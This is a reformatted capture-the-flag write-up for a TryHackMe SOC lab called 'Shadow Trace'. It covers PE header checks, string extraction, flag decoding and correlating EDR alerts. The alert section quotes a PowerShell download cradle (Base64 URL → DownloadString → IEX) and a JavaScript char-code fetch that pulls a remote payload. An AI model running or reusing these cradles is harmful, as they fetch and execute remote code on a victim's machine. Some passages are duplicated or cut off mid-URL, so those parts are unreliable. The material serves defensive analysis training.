# Shadow Trace — Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-14968D8A03B645CC`
> Repository: Telieou-source/Try_Hack_Me_Writeups
> Original path: Writeups/TryHackMe - Shadow Trace - Writeup.md
> Source: https://github.com/Telieou-source/Try_Hack_Me_Writeups/blob/9748e71cb35742cf066b7972af5ea47bd254e65f/Writeups/TryHackMe%20-%20Shadow%20Trace%20-%20Writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** TryHackMe
**Difficulty:** 

## Description

A night-shift SOC analyst gets a suspicious "company updater" (windows-update.exe) from a user's machine, plus two EDR alerts. Goal: identify the binary, pull IOCs, and correlate the alerts.

## Concept

A night-shift SOC analyst gets a suspicious "company updater" (windows-update.exe) from a user's machine, plus two EDR alerts. Goal: identify the binary, pull IOCs, and correlate the alerts.

## Objective

Reproduce the documented solution for Shadow Trace — Writeup and recover the flag.

## Prerequisites

- Windows analysis VM (in-browser split view), binary at C:\Users\DFIRUser\Desktop\windows-update.exe Tools available under C:\Users\DFIRUser\DFIR Tools (not needed — everything was done in PowerShell ISE) Task 3 alerts on a static EDR dashboard: https://static-labs.tryhackme.cloud/apps/shadow-trace/

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Architecture — read the PE header directly
- Strings — a PowerShell "strings" substitute
- Decode the flag (on-box, avoids misreading characters)
- Task 3 — Alerts analysis

## Tools

python, strings, file

## Phases

### analysis: Architecture — read the PE header directly

The PE header offset is at 0x3C; the Machine field is 2 bytes after the PE\0\0 signature.

```bash
$b=[IO.File]::ReadAllBytes('C:\Users\DFIRUser\Desktop\windows-update.exe')
$pe=[BitConverter]::ToInt32($b,0x3c)
'{0:X4}' -f [BitConverter]::ToUInt16($b,$pe+4)
# 8664  -> IMAGE_FILE_MACHINE_AMD64 (x64). (014C would be x86.)
```

### exploitation: Strings — a PowerShell "strings" substitute

Decode the bytes as both ASCII and UTF-16LE, then regex them: Notable strings:

**Expected:** $a=[Text.Encoding]::ASCII.GetString($b); $u=[Text.Encoding]::Unicode.GetString($b)

# URLs
[regex]::Matches($a+$u,'https?://[\x21-\x7e]{4,}') | % Value | sort -u

# Domains / Base64-looking blobs
[regex]::Matches($a+$u,'[A-Za-z0-9+/]{16,}={0,2}|[\w.-]+\.(com|net|org|io|thm)\b') | % Value | sort -u

# Context: domains, padded Base64, DLL imports
[regex]::Matches($a+$u,'[\x20-\x7e]{6,}') | % Value | sls 'responses|=$|THM|flag|\.dll'

### flag_recovery: Decode the flag (on-box, avoids misreading characters)

VEhN is Base64 for THM, a handy anchor for finding encoded flags.

**Expected:** $s=([regex]::Match($a,'VEhN[A-Za-z0-9+/=]+')).Value
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s))

### analysis: Task 3 — Alerts analysis

The split-view dashboard is an iframe; the full-screen link was easier to read. Two Critical alerts, both on WIN-SRV-01.tryhackme.local as CORPsvc_backup: 1. Suspicious PowerShell execution (powershell.exe, 05:55) Classic download cradle: Base64-hidden URL → DownloadString → IEX (in-memory execution). Decoded: https://tryhatme.com/dev/main.exe 2. Suspicious Browser Download (chrome.exe, 06:55) URL hidden as a char-code array; the payload is saved under a benign-looking name. Decoded: https://rea

```javascript
fetch([104,116,116,112,115,58,47,47, ... ,101,120,101].map(c=>String.fromCharCode(c)).join(''))
  .then(r=>r.blob()).then(b=>{ ... a.download='test.txt'; a.click(); ... });
```

**Expected:** (new-object system.net.webclient).DownloadString([Text.Encoding]::UTF8.GetString(
  [Convert]::FromBase64String("aHR0cHM6Ly90cnloYXRtZS5jb20vZGV2L21haW4uZXhl"))) | IEX;

### analysis: Task 3 — Alerts analysis (command 2)

The split-view dashboard is an iframe; the full-screen link was easier to read. Two Critical alerts, both on WIN-SRV-01.tryhackme.local as CORPsvc_backup: 1. Suspicious PowerShell execution (powershell.exe, 05:55) Classic download cradle: Base64-hidden URL → DownloadString → IEX (in-memory execution). Decoded: https://tryhatme.com/dev/main.exe 2. Suspicious Browser Download (chrome.exe, 06:55) URL hidden as a char-code array; the payload is saved under a benign-looking name. Decoded: https://rea

```bash
echo aHR0cHM6Ly90cnloYXRtZS5jb20vZGV2L21haW4uZXhl | base64 -d
python3 -c "print(''.join(map(chr,[104,116,116,112,115,58,47,47,...])))"
```

**Expected:** (new-object system.net.webclient).DownloadString([Text.Encoding]::UTF8.GetString(
  [Convert]::FromBase64String("aHR0cHM6Ly90cnloYXRtZS5jb20vZGV2L21haW4uZXhl"))) | IEX;

## Lessons Learned

- PowerShell alone covers basic static triage: Get-FileHash, PE Machine field, and ASCII+UTF-16 regex in place of strings.
- Search both encodings; Windows binaries often store strings as UTF-16.
- Typosquatted domains (tryhatme vs tryhackme) are a fast IOC tell.
- Recognize the common obfuscation patterns: Base64 + IEX cradles in PowerShell, char-code arrays in JavaScript.
- Decode on the analysis box when possible so OCR or retyping can't corrupt a flag.

## Source

- Repository: `Telieou-source/Try_Hack_Me_Writeups`
- Path: `Writeups/TryHackMe - Shadow Trace - Writeup.md`
- Commit: `9748e71cb35742cf066b7972af5ea47bd254e65f`
- URL: https://github.com/Telieou-source/Try_Hack_Me_Writeups/blob/9748e71cb35742cf066b7972af5ea47bd254e65f/Writeups/TryHackMe%20-%20Shadow%20Trace%20-%20Writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
